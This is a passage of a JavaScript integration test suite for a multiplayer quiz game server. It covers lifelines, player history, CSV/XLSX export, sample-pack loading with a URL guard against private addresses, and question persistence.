    s2 = await awaitState(ws, x => x.phase === 'reveal');
    ok(s2.state.aliveCount === 1, 'Doomed still eliminated even with correct tap (no revive)');

    // Reset to default for subsequent tests.
    ws.send(JSON.stringify({
      type: 'admin:action', action: 'branding:update',
      payload: { branding: { eliminatedCanAnswer: false } }
    }));
    await waitMessage(ws, m => m.type === 'branding:saved');
    try { ws.close(); p1.close(); p2.close(); } catch {}
  }

  section('Lifelines: per-type accounting + refill schedule');
  {
    // Two coverage goals here:
    //   1. Each lifeline type is independent — using 50/50 leaves askit + skip
    //      still available on the same question.
    //   2. The refill schedule actually fires when configured ('each-question').
    const ws = await adminWs();
    fireHost(ws, 'reset-game');
    let s = await awaitState(ws, x => x.phase === 'lobby');

    // Default to 'never' refill — single set per game.
    ws.send(JSON.stringify({
      type: 'admin:action', action: 'branding:update',
      payload: { branding: { lifelineRefill: 'never' } }
    }));
    await waitMessage(ws, m => m.type === 'branding:saved');

    const joinCode = s.state.joinCode;
    const p1 = await openWs();
    p1.send(JSON.stringify({ type: 'player:join', name: 'Lifeline Lou', email: 'lou@test.example', joinCode }));
    await waitMessage(p1, m => m.type === 'player:joined');
    await awaitState(ws, x => x.playerCount === 1);
    fireHost(ws, 'start-game');
    s = await awaitState(ws, x => x.phase === 'question' && x.questionIndex === 0);

    // Baseline — nothing is used.
    ok(s.state.lifelinesUsed && s.state.lifelinesUsed['5050'] === false, 'baseline: 5050 unused');
    ok(s.state.lifelinesUsed['askit'] === false, 'baseline: askit unused');
    ok(s.state.lifelinesUsed['skip'] === false, 'baseline: skip unused');
    ok(s.state.lifelineUsed === false, 'baseline: legacy boolean false (not all spent)');

    // Apply 50/50 directly. Then askit + skip must still be available.
    ws.send(JSON.stringify({ type: 'host:action', action: 'apply-lifeline', payload: { type: '5050' } }));
    s = await awaitState(ws, x => x.lifelinesUsed && x.lifelinesUsed['5050'] === true);
    ok(s.state.lifelinesUsed['5050'] === true, '5050 marked spent');
    ok(s.state.lifelinesUsed['askit'] === false, 'askit STILL available after 5050');
    ok(s.state.lifelinesUsed['skip'] === false, 'skip STILL available after 5050');
    ok(s.state.lifelineUsed === false, 'legacy boolean still false (one of three spent)');
    ok(s.state.eliminatedOptions && s.state.eliminatedOptions.length === 2, '5050 removed two wrong options');

    // Apply Ask IT on the SAME question — must succeed.
    ws.send(JSON.stringify({ type: 'host:action', action: 'apply-lifeline', payload: { type: 'askit' } }));
    s = await awaitState(ws, x => x.lifelinesUsed && x.lifelinesUsed['askit'] === true);
    ok(s.state.lifelinesUsed['askit'] === true, 'askit can be used on same question as 5050');
    ok(s.state.lifelinesUsed['skip'] === false, 'skip still available after 5050 + askit');

    // Try to re-use 5050 — should be rejected (still phase=question).
    ws.send(JSON.stringify({ type: 'host:action', action: 'apply-lifeline', payload: { type: '5050' } }));
    await new Promise(r => setTimeout(r, 150));
    // No state change expected; latest snapshot must still show only two used.
    ok(s.state.lifelinesUsed['5050'] === true && s.state.lifelinesUsed['skip'] === false, 're-use of 5050 was a no-op');

    // Apply Skip — phase moves to reveal and all three are spent.
    ws.send(JSON.stringify({ type: 'host:action', action: 'apply-lifeline', payload: { type: 'skip' } }));
    s = await awaitState(ws, x => x.phase === 'reveal');
    ok(s.state.lifelinesUsed['skip'] === true, 'skip marked spent');
    ok(s.state.lifelineUsed === true, 'legacy boolean true once all three spent');

    // Now move to Q2 with 'never' refill — all three should remain spent.
    fireHost(ws, 'next-question');
    s = await awaitState(ws, x => x.phase === 'question' && x.questionIndex === 1);
    ok(s.state.lifelinesUsed['5050'] === true && s.state.lifelinesUsed['askit'] === true && s.state.lifelinesUsed['skip'] === true,
       "never refill: all still spent on Q2");

    // Switch to 'each-question' and advance — the next question must refill.
    ws.send(JSON.stringify({
      type: 'admin:action', action: 'branding:update',
      payload: { branding: { lifelineRefill: 'each-question' } }
    }));
    await waitMessage(ws, m => m.type === 'branding:saved');
    // Close current question and move to Q3.
    fireHost(ws, 'close-question');
    await awaitState(ws, x => x.phase === 'reveal' && x.questionIndex === 1);
    fireHost(ws, 'next-question');
    s = await awaitState(ws, x => x.phase === 'question' && x.questionIndex === 2);
    ok(s.state.lifelinesUsed['5050'] === false && s.state.lifelinesUsed['askit'] === false && s.state.lifelinesUsed['skip'] === false,
       "each-question refill: Q3 has all three lifelines back");

    // Reset for downstream tests.
    ws.send(JSON.stringify({
      type: 'admin:action', action: 'branding:update',
      payload: { branding: { lifelineRefill: 'never' } }
    }));
    await waitMessage(ws, m => m.type === 'branding:saved');
    try { ws.close(); p1.close(); } catch {}
  }

  section('Player state: history + correctCount + end-of-game review');
  {
    // Use a persistent admin-state tracker — captures every admin:state push so
    // we don't lose messages between awaits (the per-test awaitState helpers
    // use one-shot listeners which race with rapid pushAll bursts).
    const a = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: a.cookie });
    const adminLatest = { state: null };
    ws.on('message', raw => {
      try { const m = JSON.parse(raw); if (m.type === 'admin:state') adminLatest.state = m.state; } catch {}
    });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    async function until(pred, timeout = 4000) {
      const start = Date.now();
      while (Date.now() - start < timeout) {
        if (adminLatest.state && pred(adminLatest.state)) return adminLatest.state;
        await new Promise(r => setTimeout(r, 30));
      }
      throw new Error('until() timed out; last phase=' + (adminLatest.state && adminLatest.state.phase));
    }
    function fire(action, payload) {
      ws.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: action, hostPayload: payload || {} } }));
    }

    // Reset to a clean game with the sample bank. reset-game first (works in
    // any phase) so the subsequent reset-defaults isn't blocked by the prior
    // test leaving us in 'reveal' or 'question' phase.
    fire('reset-game');
    await until(x => x.phase === 'lobby');
    ws.send(JSON.stringify({ type: 'admin:action', action: 'questions:reset-defaults' }));
    await waitMessage(ws, m => m.type === 'admin:questions', 3000);
    const s = await until(x => x.phase === 'lobby' && x.totalQuestions === 10);
    const joinCode = s.joinCode;

    // Helper: capture the most recent player:state for one socket.
    function trackPlayer(pws) {
      const state = { last: null };
      pws.on('message', raw => {
        try { const m = JSON.parse(raw); if (m.type === 'player:state') state.last = m.state; } catch {}
      });
      return state;
    }

    const p1 = await openWs();
    const p1State = trackPlayer(p1);
    p1.send(JSON.stringify({ type: 'player:join', name: 'Alpha', email: 'alpha@review.example', joinCode }));
    await waitMessage(p1, m => m.type === 'player:joined');

    // Enable engagement mode so eliminated players can keep tapping.
    ws.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: { eliminatedCanAnswer: true } } }));
    await waitMessage(ws, m => m.type === 'branding:saved');
    await until(x => x.playerCount === 1);

    fire('start-game');
    await until(x => x.phase === 'question' && x.questionIndex === 0);

    // Q1 correct=1; Alpha answers wrong (0) → will be eliminated.
    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 0 }));
    await until(x => x.liveAnswerTally && x.liveAnswerTally.answeredAlive === 1);
    fire('close-question');
    await until(x => x.phase === 'reveal');
    // Allow the post-close pushAll to land on the player.
    await new Promise(r => setTimeout(r, 100));
    ok(p1State.last && Array.isArray(p1State.last.you.history) && p1State.last.you.history.length === 1, 'history present after Q1 close');
    ok(p1State.last.you.history[0].correct === false, 'Q1 marked wrong in history');
    ok(p1State.last.you.correctCount === 0, 'correctCount=0 after a wrong answer');
    ok(p1State.last.you.answeredCount === 1, 'answeredCount=1');
    ok(p1State.last.you.alive === false, 'player eliminated');

    // Advance to Q2 — Alpha is eliminated but engagement mode lets them keep tapping.
    fire('next-question');
    await until(x => x.phase === 'question' && x.questionIndex === 1);
    // Q2 correct=2. Eliminated Alpha answers correctly (2) — counts as a correct
    // tally but doesn't revive them or score points.
    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 2 }));
    await until(x => x.liveAnswerTally && x.liveAnswerTally.answeredEliminated === 1);
    fire('close-question');
    await until(x => x.phase === 'reveal');
    await new Promise(r => setTimeout(r, 100));
    ok(p1State.last.you.history.length === 2, 'history grew to 2 entries');
    ok(p1State.last.you.history[1].correct === true, 'Q2 marked correct in history (eliminated player can still get correct)');
    ok(p1State.last.you.history[1].wasAlive === false, 'Q2 entry remembers player was already eliminated');
    ok(p1State.last.you.correctCount === 1, 'correctCount=1 includes post-elimination correct answers');
    ok(p1State.last.you.score === 0, 'score still 0 — eliminated players never accrue points');

    // The end-of-game review only appears when phase=end. Verify it's null during gameplay.
    ok(p1State.last.review == null, 'review payload null during question phase');

    // Walk to end. With only 1 player and they're already eliminated, after Q10
    // the game ends (no survivors path). Keep advancing next-question and
    // close-question alternately until phase = end.
    for (let i = 2; i < 12 && adminLatest.state.phase !== 'end'; i++) {
      fire('next-question');
      const ns = await until(x => x.phase === 'question' || x.phase === 'end');
      if (ns.phase === 'end') break;
      fire('close-question');
      await until(x => x.phase === 'reveal');
      await new Promise(r => setTimeout(r, 80));
    }
    // Give the last push a moment.
    for (let k = 0; k < 20 && (!p1State.last || p1State.last.phase !== 'end'); k++) {
      await new Promise(r => setTimeout(r, 100));
    }
    ok(p1State.last && p1State.last.phase === 'end', 'game reached end phase');
    ok(p1State.last.review && Array.isArray(p1State.last.review.main), 'review payload present at game end');
    ok(p1State.last.review.main.length > 0, 'review.main has questions');
    ok(p1State.last.review.main[0].correct != null, 'review exposes correct answer index');
    ok(typeof p1State.last.review.main[0].lesson === 'string', 'review exposes lesson text');

    // Cleanup
    ws.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: { eliminatedCanAnswer: false } } }));
    await waitMessage(ws, m => m.type === 'branding:saved');
    try { ws.close(); p1.close(); } catch {}
  }

  section('CSV export: header + per-question history columns');
  {
    // Persistent admin-state tracker, same pattern as the player-state test.
    const a = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: a.cookie });
    const adminLatest = { state: null };
    ws.on('message', raw => { try { const m = JSON.parse(raw); if (m.type === 'admin:state') adminLatest.state = m.state; } catch {} });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    async function until(pred, timeout = 4000) {
      const start = Date.now();
      while (Date.now() - start < timeout) {
        if (adminLatest.state && pred(adminLatest.state)) return adminLatest.state;
        await new Promise(r => setTimeout(r, 30));
      }
      throw new Error('until() timed out; phase=' + (adminLatest.state && adminLatest.state.phase));
    }
    function fire(action) {
      ws.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: action, hostPayload: {} } }));
    }

    fire('reset-game');
    await until(s => s.phase === 'lobby');
    ws.send(JSON.stringify({ type: 'admin:action', action: 'questions:reset-defaults' }));
    await waitMessage(ws, m => m.type === 'admin:questions');
    await until(s => s.phase === 'lobby' && s.totalQuestions === 10);
    const joinCode = adminLatest.state.joinCode;

    // One player joins; engagement mode is enabled so eliminated players keep playing.
    const p1 = await openWs();
    p1.send(JSON.stringify({ type: 'player:join', name: 'CSV Test', email: 'csv@test.example', joinCode }));
    await waitMessage(p1, m => m.type === 'player:joined');
    ws.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: { eliminatedCanAnswer: true } } }));
    await waitMessage(ws, m => m.type === 'branding:saved');

    fire('start-game');
    await until(s => s.phase === 'question' && s.questionIndex === 0);
    // Q1 correct=1 — player picks wrong (0) → eliminated.
    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 0 }));
    await until(s => s.liveAnswerTally && s.liveAnswerTally.answeredAlive === 1);
    fire('close-question');
    await until(s => s.phase === 'reveal');
    fire('next-question');
    await until(s => s.phase === 'question' && s.questionIndex === 1);
    // Q2 correct=2 — eliminated player picks right (2). Should land in CSV
    // as "correct (eliminated)".
    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 2 }));
    await until(s => s.liveAnswerTally && s.liveAnswerTally.answeredEliminated === 1);
    fire('close-question');
    await until(s => s.phase === 'reveal');
    fire('next-question');
    await until(s => s.phase === 'question' && s.questionIndex === 2);
    // Q3 correct=2 — eliminated player picks 0 (wrong, still answered).
    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 0 }));
    await until(s => s.liveAnswerTally && s.liveAnswerTally.answeredEliminated === 1);
    fire('close-question');
    await until(s => s.phase === 'reveal');
    // Q4: player skips entirely (no answer).
    fire('next-question');
    await until(s => s.phase === 'question' && s.questionIndex === 3);
    fire('close-question');
    await until(s => s.phase === 'reveal');

    // Fetch CSV. Use the same cookie helper.
    const r = await request('GET', '/results.csv', { headers: { Cookie: a.cookie } });
    ok(r.status === 200, '/results.csv → 200');
    const lines = r.body.split('\r\n').filter(Boolean);
    ok(lines.length >= 2, 'CSV has header + at least one data row');
    const header = lines[0];
    ok(header.includes('"Total correct (all answers)"'), 'header has Total correct');
    ok(header.includes('"Total answered"'),              'header has Total answered');
    ok(header.includes('"Q1 answer"') && header.includes('"Q1 result"'), 'header has Q1 answer + result');
    ok(header.includes('"Q10 answer"'),                  'header has Q10 answer (10 main questions)');
    ok(header.includes('"B1 answer"') && header.includes('"B5 answer"'), 'header has B1..B5 bonus columns');

    const playerRow = lines[1];
    ok(playerRow.includes('"CSV Test"'),        'player name in row');
    ok(playerRow.includes('"A"'),               'Q1 answer "A" recorded');
    ok(playerRow.includes('"wrong"'),           'Q1 result includes "wrong"');
    ok(playerRow.includes('"C"'),               'Q2 answer "C" recorded (eliminated player still answered)');
    ok(playerRow.includes('"correct (eliminated)"'),  'Q2 result tagged as eliminated');
    ok(playerRow.includes('"wrong (eliminated)"'),    'Q3 result tagged as eliminated');
    ok(playerRow.includes('"no answer"'),       'Q4 result "no answer" recorded');
    ok(playerRow.includes('"—"'),               'Q4 answer placeholder "—"');

    // Reset to default so subsequent tests aren't affected.
    ws.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: { eliminatedCanAnswer: false } } }));
    await waitMessage(ws, m => m.type === 'branding:saved');
    try { ws.close(); p1.close(); } catch {}
  }

  section('Sample packs: fetchJsonSafe rejections (URL guard)');
  {
    async function shouldReject(promise, matchRe, label) {
      try { await promise; ok(false, label + ' (expected throw, got success)'); }
      catch (e) { ok(matchRe.test(e.message), label + ' (' + e.message + ')'); }
    }
    await shouldReject(fetchJsonSafe('http://example.com/x'),     /https/,                    'http:// rejected');
    await shouldReject(fetchJsonSafe('https://localhost/x'),      /(loopback|private)/i,      'https://localhost rejected');
    await shouldReject(fetchJsonSafe('https://127.0.0.1/x'),      /(loopback)/i,              'https://127.0.0.1 rejected');
    await shouldReject(fetchJsonSafe('https://192.168.1.1/x'),    /(loopback|private)/i,      'https://192.168.* rejected');
    await shouldReject(fetchJsonSafe('https://10.0.0.5/x'),       /(loopback|private)/i,      'https://10.0.0.* rejected');
    await shouldReject(fetchJsonSafe('https://172.16.0.5/x'),     /private/,                  'https://172.16.* rejected');
    await shouldReject(fetchJsonSafe('not a url at all'),         /invalid/,                  'garbage URL rejected');
    await shouldReject(fetchJsonSafe('ftp://example.com/x'),      /https/,                    'ftp:// rejected');
  }

  // (Note: the samples:list + samples:load integration test was moved to AFTER
  // the XLSX test below — it dirty-resets the game which would wipe the player
  // history the XLSX test depends on.)

  section('XLSX export: valid zip + styled cells');
  {
    // Re-use the same admin WS pattern from the test above. Game state was
    // already populated (CSV test left a 1-player game in 'reveal' on Q4).
    const a = await loginAs('admin', process.env.ADMIN_TOKEN);
    const r = await request('GET', '/results.xlsx', { headers: { Cookie: a.cookie } });
    ok(r.status === 200, '/results.xlsx → 200');
    ok((r.headers['content-type'] || '').includes('spreadsheetml'), 'Content-Type is XLSX');
    ok((r.headers['content-disposition'] || '').includes('.xlsx'), 'filename has .xlsx extension');

    // Use the raw Buffer (not the UTF-8-decoded body, which mangles binary).
    const body = r.buffer;
    ok(body.length > 200, 'xlsx body is non-trivial size: ' + body.length + ' bytes');
    // ZIP local-file-header magic: 'PK\x03\x04' (0x04034b50 little-endian).
    ok(body[0] === 0x50 && body[1] === 0x4b && body[2] === 0x03 && body[3] === 0x04, 'starts with ZIP local-header signature (PK\\x03\\x04)');
    // End-of-central-directory signature 'PK\x05\x06' should be near the end.
    let foundEocd = false;
    for (let i = body.length - 22; i >= Math.max(0, body.length - 1024); i--) {
      if (body[i] === 0x50 && body[i+1] === 0x4b && body[i+2] === 0x05 && body[i+3] === 0x06) { foundEocd = true; break; }
    }
    ok(foundEocd, 'ends with EOCD signature (PK\\x05\\x06)');

    // Quick parse: the central directory lists file names — make sure we ship
    // all the expected parts.
    const text = body.toString('latin1');
    ['[Content_Types].xml', '_rels/.rels', 'xl/workbook.xml',
     'xl/_rels/workbook.xml.rels', 'xl/styles.xml', 'xl/worksheets/sheet1.xml'
    ].forEach(name => {
      ok(text.includes(name), 'archive contains ' + name);
    });

    // Decompress the sheet to verify cell content. Use unzip via zlib.
    const zlib = require('zlib');
    // Find sheet1.xml local-file header by signature + name; reading the
    // compressed payload requires the offset + sizes from the central
    // directory. Simpler approach: decode the LFH directly.
    function extract(buf, fileName) {
      const target = Buffer.from(fileName, 'utf8');
      for (let i = 0; i < buf.length - 30; i++) {
        if (buf[i] === 0x50 && buf[i+1] === 0x4b && buf[i+2] === 0x03 && buf[i+3] === 0x04) {
          const nameLen = buf.readUInt16LE(i + 26);
          const extraLen = buf.readUInt16LE(i + 28);
          const name = buf.slice(i + 30, i + 30 + nameLen);
          if (name.equals(target)) {
            const compMethod = buf.readUInt16LE(i + 8);
            const compSize = buf.readUInt32LE(i + 18);
            const dataStart = i + 30 + nameLen + extraLen;
            const compressed = buf.slice(dataStart, dataStart + compSize);
            return compMethod === 0 ? compressed : zlib.inflateRawSync(compressed);
          }
        }
      }
      return null;
    }
    const sheet = extract(body, 'xl/worksheets/sheet1.xml');
    ok(sheet && sheet.length > 100, 'sheet1.xml extracted from archive');
    const sheetText = sheet.toString('utf8');
    ok(sheetText.includes('<sheetData>'), 'sheet1.xml has sheetData');
    ok(sheetText.includes('Q1 answer') && sheetText.includes('Q1 result'), 'sheet1.xml has per-question columns');
    ok(sheetText.includes('Total correct (all answers)'), 'sheet1.xml has summary columns');
    // The "CSV Test" player from the prior test should show up here. Style
    // ids should be present too (s="2" for green correct, s="3" for red wrong).
    ok(/s="(2|3|4|5|6)"/.test(sheetText), 'sheet1.xml has at least one styled per-question cell');

    // Make sure the styles part defines the green and red fills.
    const styles = extract(body, 'xl/styles.xml').toString('utf8');
    ok(styles.includes('FFC6EFCE'), 'styles.xml defines green fill (#C6EFCE)');
    ok(styles.includes('FFFFC7CE'), 'styles.xml defines red fill (#FFC7CE)');
    ok(styles.includes('FFFFEB9C'), 'styles.xml defines amber fill (#FFEB9C)');
  }

  section('Sample packs: samples:list + samples:load round-trip');
  {
    // Stub global.fetch so the test doesn't actually hit the network.
    const MANIFEST_URL = 'https://samples.test/manifest.json';
    const PACK_URL     = 'https://samples.test/nature.json';
    const BAD_PACK_URL = 'https://samples.test/bad.json';
    const EMPTY_PACK_URL = 'https://samples.test/empty.json';
    const fakeManifest = {
      packs: [
        { id: 'nature', title: 'Nature Quiz', category: 'nature', description: 'Test pack', url: PACK_URL, questions: 1, bonus: 1 },
        { id: 'bad', title: 'Bad Quiz', category: 'bad', description: 'Malformed pack', url: BAD_PACK_URL, questions: 1, bonus: 0 },
        { id: 'empty', title: 'Empty Quiz', category: 'empty', description: 'No main bank', url: EMPTY_PACK_URL, questions: 0, bonus: 1 },
      ],
    };
    const fakePack = {
      title: 'Nature Quiz',
      category: 'nature',
      tagline: 'Wildlife & Ecosystems',
      main:  [{ q: 'Largest mammal?', options: ['Elephant','Blue whale','T-rex','Croc'], correct: 1, lesson: 'Blue whales!' }],
      bonus: [{ q: 'Bonus Q',          options: ['A','B','C','D'],                       correct: 0, lesson: 'Bonus L' }],
    };
    const fakeBadPack = {
      title: 'Bad Quiz',
      category: 'bad',
      main: [{ q: 'Malformed?', options: ['A','B','C'], correct: 0, lesson: 'Missing an option' }],
      bonus: []
    };
    const fakeEmptyPack = {
      title: 'Empty Quiz',
      category: 'empty',
      main: [],
      bonus: [{ q: 'Bonus only?', options: ['A','B','C','D'], correct: 0, lesson: 'No main bank' }]
    };
    const origFetch = global.fetch;
    global.fetch = async (url) => {
      const body = url === MANIFEST_URL ? fakeManifest
                 : url === PACK_URL     ? fakePack
                 : url === BAD_PACK_URL ? fakeBadPack
                 : url === EMPTY_PACK_URL ? fakeEmptyPack
                 : null;
      if (!body) return { ok: false, status: 404 };
      const bytes = Buffer.from(JSON.stringify(body));
      let yielded = false;
      const reader = {
        read: async () => yielded ? { done: true } : (yielded = true, { value: bytes, done: false }),
      };
      return { ok: true, status: 200, headers: { get: () => 'application/json' }, body: { getReader: () => reader } };
    };
    try {
      const a = await loginAs('admin', process.env.ADMIN_TOKEN);
      const ws = await openWs({ cookie: a.cookie });
      const adminLatest = { state: null };
      ws.on('message', raw => { try { const m = JSON.parse(raw); if (m.type === 'admin:state') adminLatest.state = m.state; } catch {} });
      ws.send(JSON.stringify({ type: 'admin:hello' }));
      await waitMessage(ws, m => m.type === 'admin:init');
      async function until(pred, timeout = 4000) {
        const start = Date.now();
        while (Date.now() - start < timeout) {
          if (adminLatest.state && pred(adminLatest.state)) return adminLatest.state;
          await new Promise(r => setTimeout(r, 30));
        }
        throw new Error('until() timed out');
      }
      function fire(action) { ws.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: action, hostPayload: {} } })); }

      fire('reset-game');
      await until(s => s.phase === 'lobby');

      // 1. samples:list returns the manifest.
      ws.send(JSON.stringify({ type: 'admin:action', action: 'samples:list', payload: {} }));
      const list = await waitMessage(ws, m => m.type === 'samples:list' || m.type === 'error', 3000);
      ok(list.type === 'samples:list', 'samples:list returned (no error: ' + (list.error || '') + ')');
      ok(Array.isArray(list.packs) && list.packs.length === 3, 'manifest returned 3 packs');
      ok(list.packs[0].id === 'nature', 'pack id surfaced');
      ok(list.packs[0].category === 'nature', 'pack category surfaced');
      ok(list.sourceUrl === MANIFEST_URL, 'sourceUrl echoed back');

      // 2. samples:load fetches the pack and replaces banks.
      ws.send(JSON.stringify({ type: 'admin:action', action: 'samples:load', payload: { packId: 'nature' } }));
      const loaded = await waitMessage(ws, m => m.type === 'samples:loaded' || m.type === 'error', 3000);
      ok(loaded.type === 'samples:loaded', 'samples:loaded returned (no error: ' + (loaded.error || '') + ')');
      ok(loaded.mainCount === 1 && loaded.bonusCount === 1, 'loaded counts match the pack');
      ok(loaded.pack.title === 'Nature Quiz', 'loaded.pack.title');
      ok(loaded.pack.category === 'nature',   'loaded.pack.category');

      // 3. /branding.json reflects the new quizTitle + quizCategory.
      const r = await request('GET', '/branding.json');
      const b = JSON.parse(r.body);
      ok(b.quizTitle === 'Nature Quiz',        '/branding.json quizTitle updated');
      ok(b.quizCategory === 'nature',          '/branding.json quizCategory updated');
      ok(b.tagline === 'Wildlife &amp; Ecosystems', '/branding.json tagline updated (sanitised)');

      // 4. A later partial branding save preserves sample metadata.
      ws.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: { companyName: 'After Sample Save' } } }));
      const savedBranding = await waitMessage(ws, m => m.type === 'branding:saved' || m.type === 'error', 2000);
      ok(savedBranding.type === 'branding:saved', 'partial branding save after sample load succeeds');
      const r2 = await request('GET', '/branding.json');
      const b2 = JSON.parse(r2.body);
      ok(b2.quizTitle === 'Nature Quiz' && b2.quizCategory === 'nature', 'partial branding save preserves quizTitle + quizCategory');

      // 5. Unknown pack id returns an error.
      ws.send(JSON.stringify({ type: 'admin:action', action: 'samples:load', payload: { packId: 'nonexistent' } }));
      const err = await waitMessage(ws, m => m.type === 'error' || m.type === 'samples:loaded', 2000);
      ok(err.type === 'error' && /not found/.test(err.error || ''), 'unknown pack id rejected');
      ok(err.scope === 'samples', 'sample-pack errors carry scope=samples so the modal can show them');

      // 6. Malformed and empty-main sample packs are rejected instead of partially sanitised.
      ws.send(JSON.stringify({ type: 'admin:action', action: 'samples:load', payload: { packId: 'bad' } }));
      const bad = await waitMessage(ws, m => m.type === 'error' || m.type === 'samples:loaded', 2000);
      ok(bad.type === 'error' && /4 options/i.test(bad.error || ''), 'malformed sample pack rejected');

      ws.send(JSON.stringify({ type: 'admin:action', action: 'samples:load', payload: { packId: 'empty' } }));
      const empty = await waitMessage(ws, m => m.type === 'error' || m.type === 'samples:loaded', 2000);
      ok(empty.type === 'error' && /at least one main/i.test(empty.error || ''), 'empty-main sample pack rejected');

      try { ws.close(); } catch {}
    } finally {
      global.fetch = origFetch;
    }
  }

  section('Live tally: hidden outside question phase');
  {
    const ws = await adminWs();
    fireHost(ws, 'reset-game');
    const s = await awaitState(ws, x => x.phase === 'lobby');
    ok(s.state.liveAnswerTally === null, 'liveAnswerTally is null in lobby phase');
    try { ws.close(); } catch {}
  }
}

// ----------------------------------------------------------------------------
// Empty-start + question persistence
// ----------------------------------------------------------------------------
async function emptyStartTests() {
  section('Empty start: loadQuestionsFromDisk returns empty when file missing');
  try { fs.unlinkSync(QUESTIONS_PATH); } catch {}
  const loaded = loadQuestionsFromDisk();
  ok(loaded.main.length === 0 && loaded.bonus.length === 0, 'missing file → {main:[], bonus:[]}');

  async function adminWs() {
    const a = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: a.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    return ws;
  }

  section('Persistence: questions:update writes data/questions.json');
  {
    const ws = await adminWs();
    ws.send(JSON.stringify({
      type: 'admin:action', action: 'questions:update',
      payload: {
        main:  [{ q: 'Persisted Q', options: ['a','b','c','d'], correct: 0, lesson: 'L' }],
        bonus: [{ q: 'Persisted B', options: ['1','2','3','4'], correct: 1, lesson: 'BL' }]
      }
    }));
    await waitMessage(ws, m => m.type === 'admin:questions', 3000);
    // Allow the synchronous fs.writeFileSync to land — should be instant.
    ok(fs.existsSync(QUESTIONS_PATH), 'questions.json exists on disk');
    const onDisk = JSON.parse(fs.readFileSync(QUESTIONS_PATH, 'utf8'));
    ok(onDisk.main.length === 1 && onDisk.main[0].q === 'Persisted Q', 'disk has the main question');
    ok(onDisk.bonus.length === 1 && onDisk.bonus[0].q === 'Persisted B', 'disk has the bonus question');
    // loadQuestionsFromDisk now reads the same values (simulates fresh boot).
    const reloaded = loadQuestionsFromDisk();
    ok(reloaded.main[0].q === 'Persisted Q', 'loadQuestionsFromDisk restores after a "restart"');
    try { ws.close(); } catch {}
  }

  section('Persistence: questions:reset-defaults also writes to disk');
  {
    const ws = await adminWs();
    ws.send(JSON.stringify({ type: 'admin:action', action: 'questions:reset-defaults' }));
    await waitMessage(ws, m => m.type === 'admin:questions', 3000);
    const onDisk = JSON.parse(fs.readFileSync(QUESTIONS_PATH, 'utf8'));
    ok(onDisk.main.length === 10 && onDisk.bonus.length === 5, 'sample bank persisted (10 main + 5 bonus)');
    try { ws.close(); } catch {}
  }

  section('Start refused when bank is empty');
  {
    const ws = await adminWs();
    // Wipe the bank via admin questions:update.
    ws.send(JSON.stringify({
      type: 'admin:action', action: 'questions:update',
      payload: { main: [], bonus: [] }
    }));
    await waitMessage(ws, m => m.type === 'admin:questions', 3000);

    // Make sure we're in lobby phase by resetting the game.
    ws.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: 'reset-game' } }));
    // Pump until we see lobby with totalQuestions=0.
    async function next() { return waitMessage(ws, m => m.type === 'admin:state', 1500); }
    let s = await next();
    while (s.state.phase !== 'lobby' || s.state.totalQuestions !== 0) {
      s = await next().catch(() => null);
      if (!s) break;
    }
    ok(s && s.state.phase === 'lobby' && s.state.totalQuestions === 0, 'baseline: lobby + 0 questions');

    // Fire start-game — server should ignore.
    ws.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: 'start-game' } }));
    await new Promise(r => setTimeout(r, 250));
    // Force a state push via a no-op host action so we can inspect phase.
    ws.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: 'cancel-lifeline-vote' } }));
    const after = await waitMessage(ws, m => m.type === 'admin:state', 2000);
    ok(after.state.phase === 'lobby', 'start-game refused — phase stayed at lobby');

    try { ws.close(); } catch {}
  }
}

// ----------------------------------------------------------------------------
// Return-to-lobby host action
// ----------------------------------------------------------------------------
async function returnToLobbyTests() {
  // Reset to a clean baseline: admin fires reset-game so any prior tests don't
  // bleed in. Then we drive the game forward and back.
  async function adminWs() {
    const a = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: a.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    // Drain the post-hello admin:state push so subsequent awaitState calls
    // don't accidentally consume the pre-reset (stale joinCode) state. See
    // the equivalent comment in liveTallyTests' adminWs().
    await waitMessage(ws, m => m.type === 'admin:state', 2000).catch(() => null);
    return ws;
  }
  function fireHost(ws, action, payload) {
    ws.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: action, hostPayload: payload || {} } }));
  }
  async function nextStateAfter(ws) {
    // Some host actions trigger multiple admin:state pushes (pushAll runs
    // host/player/admin). Wait until we get one that arrives shortly after.
    return await waitMessage(ws, m => m.type === 'admin:state', 2000);
  }

  // Earlier tests may have shrunk the question bank (an XSS-sanitisation test
  // wrote a single-question payload). Restore the defaults so the multi-Q flow
  // here doesn't run off the end of the array.
  {
    const ws = await loginAs('admin', process.env.ADMIN_TOKEN);
    const wsClient = await openWs({ cookie: ws.cookie });
    wsClient.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(wsClient, m => m.type === 'admin:init');
    wsClient.send(JSON.stringify({ type: 'admin:action', action: 'questions:reset-defaults' }));
